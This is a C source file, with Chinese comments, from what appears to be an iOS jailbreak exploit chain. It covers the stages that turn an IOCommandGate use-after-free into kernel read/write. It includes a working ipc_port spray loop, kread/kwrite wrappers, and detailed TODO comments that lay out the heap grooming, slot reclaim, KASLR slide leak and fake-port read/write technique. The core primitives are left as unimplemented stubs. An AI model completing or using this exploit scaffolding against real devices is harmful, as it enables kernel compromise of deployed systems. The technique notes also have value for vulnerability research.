// jb26 :: stage2~4 —— UAF 变成任意读写
//
// 这一段没有公开实现，是整条链的硬核部分。下面把「标准打法」写成可执行骨架，
// 每个 TODO 都写明要用什么技巧、以及验收标准。不要在真机上绕过 TODO 直接跑，
// 会反复 panic 并可能损坏 APFS。
//
// 打法（IOCommandGate 类 UAF 的通用路线）：
//   stage2  groom  : 摸清 IOCommandGate 落在哪个 kalloc 区（通常是 kalloc-128~512），
//                    用同 size 的对象把这块区先铺满再清空，让释放后的槽位可预测。
//   stage3  reclaim: 用 ipc_port 占回槽位。port 结构体里含 ip_kobject、ip_receiver，
//                    以及可被用户态读回的字段，是天然的「可控内容 + 可泄漏指针」载体。
//   stage4  r/w    : 让内核把 stale gate 指针当 port 用（或反过来），实现：
//                    - 读：把目标地址塞进 port 的某个指针字段，通过 mach_port API 读回
//                    - 写：同上，走 IPC 消息体
//                    关键在于摸对伪造对象的字段布局，让 kernel 认为它就是
//                    一个合法的 IOCommandGate / ipc_port。
//
// 参数来源：tools/analyze_probe.py 读 zone_probe 的输出后生成 chain/stage2_params.h
#include "exploit.h"

#include <mach/mach.h>
#include <stdlib.h>
#include <string.h>

#if __has_include("stage2_params.h")
#include "stage2_params.h"
#endif

#ifndef JB26_SPRAY_PORTS
#define JB26_SPRAY_PORTS 0x800
#endif
#ifndef JB26_SIZE_CLASS
#define JB26_SIZE_CLASS 128
#endif
#ifndef JB26_RACE_CALLERS
#define JB26_RACE_CALLERS 8
#endif
#ifndef JB26_RACE_CLOSERS
#define JB26_RACE_CLOSERS 4
#endif

static bool g_rw_ready = false;
static uint64_t g_slide = 0;
static jb26_offsets_t g_off;

static mach_port_t g_ports[JB26_SPRAY_PORTS];

int uaf_groom(void)
{
    // TODO(1): 确定 zone 大小。做法：跑 zone_probe，取 pipe_spray 里
    //   「能打满 + 每字节开销最高」那一档作为候选，再用 A/B 验证：
    //   占位前触发 panic，记下 off:72 里 ptr 的低字节特征；占位后再触发，看是否变化。
    //   验收：同一 size class 的分配能稳定复用刚释放的槽位。
    jb26_log("stage2 groom: 候选 class=%d, 占位数量=%d（待 A/B 验证）",
             JB26_SIZE_CLASS, JB26_SPRAY_PORTS);
    return -1;
}

int uaf_reclaim(void)
{
    // TODO(2): 端口喷射。mach_port_allocate 出来的 ipc_port 与 IOCommandGate 不同 zone，
    //   需要先确认 size 匹配，再决定是否用 pipe buffer / IOSurface 做同 size 占位。
    //   验收：mach_port_kobject 能返回被我们占住的地址。
    for (int i = 0; i < JB26_SPRAY_PORTS; i++) {
        mach_port_t p = MACH_PORT_NULL;
        if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &p) != KERN_SUCCESS) {
            jb26_log("port 喷射在 %d 处失败", i);
            return -1;
        }
        g_ports[i] = p;
    }
    jb26_log("stage3 reclaim: 喷了 %d 个 port（布局对接仍 TODO）", JB26_SPRAY_PORTS);
    return -1;
}

int uaf_leak_slide(uint64_t *slide_out)
{
    // TODO(3): slide 泄漏。可选路径：
    //   a) port 结构里指向 kernel 的字段（ip_kobject / ip_receiver）经 mach_port_kobject 读回；
    //   b) 读 kernproc 附近的已知指针，减去静态 vmaddr 得到 slide。
    //   验收：slide 必须 0x200000 对齐，且 kernel_base + slide 落在 0xfffffff0 段。
    jb26_log("stage4 leak: TODO 未实现");
    (void)slide_out;
    return -1;
}

int uaf_build_rw(void)
{
    // TODO(4): 建立 kread/kwrite。最小可行方案是伪造 ipc_port 的 ip_kobject
    //   指向目标地址，用 mach_port_get_refs / mach_port_insert_right 的副作用
    //   完成 8 字节读写；也可以走 IOSurface 的 set_value 路径。
    //   验收：kread64(kernel_base) 能读出 Mach-O 头。
    if (!g_rw_ready) {
        jb26_log("stage4 rw: TODO 未实现");
        return -1;
    }
    return 0;
}

uint64_t kread64(uint64_t addr)
{
    uint64_t v = 0;
    if (!g_rw_ready) {
        return 0;
    }
    kread_buf(addr, &v, sizeof(v));
    return v;
}

uint32_t kread32(uint64_t addr)
{
    uint32_t v = 0;
    if (!g_rw_ready) {
        return 0;
    }
    kread_buf(addr, &v, sizeof(v));
    return v;
}

void kwrite64(uint64_t addr, uint64_t val)
{
    if (!g_rw_ready) {
        return;
    }
    // TODO(5): 与 kread 同一条原语的反向使用
    (void)addr;
    (void)val;
}

void kwrite32(uint64_t addr, uint32_t val)
{
    kwrite64(addr, (kread64(addr & ~7ULL) & ~(0xFFFFFFFFULL << ((addr & 7) * 8)))
                   | ((uint64_t)val << ((addr & 7) * 8)));
}

int kread_buf(uint64_t addr, void *buf, size_t len)
{
    if (!g_rw_ready) {
        return -1;
    }
    uint8_t *out = (uint8_t *)buf;
    for (size_t i = 0; i < len; i += 8) {
        uint64_t chunk = 0;  // TODO(6): 接真实读原语
        size_t n = (len - i < 8) ? (len - i) : 8;
        memcpy(out + i, &chunk, n);
    }
    return 0;
}

// 给 main 用：把 offsets.json 读进来的值塞进全局
void jb26_set_offsets(const jb26_offsets_t *off)
{
    g_off = *off;
    g_slide = off->kernel_slide;
}
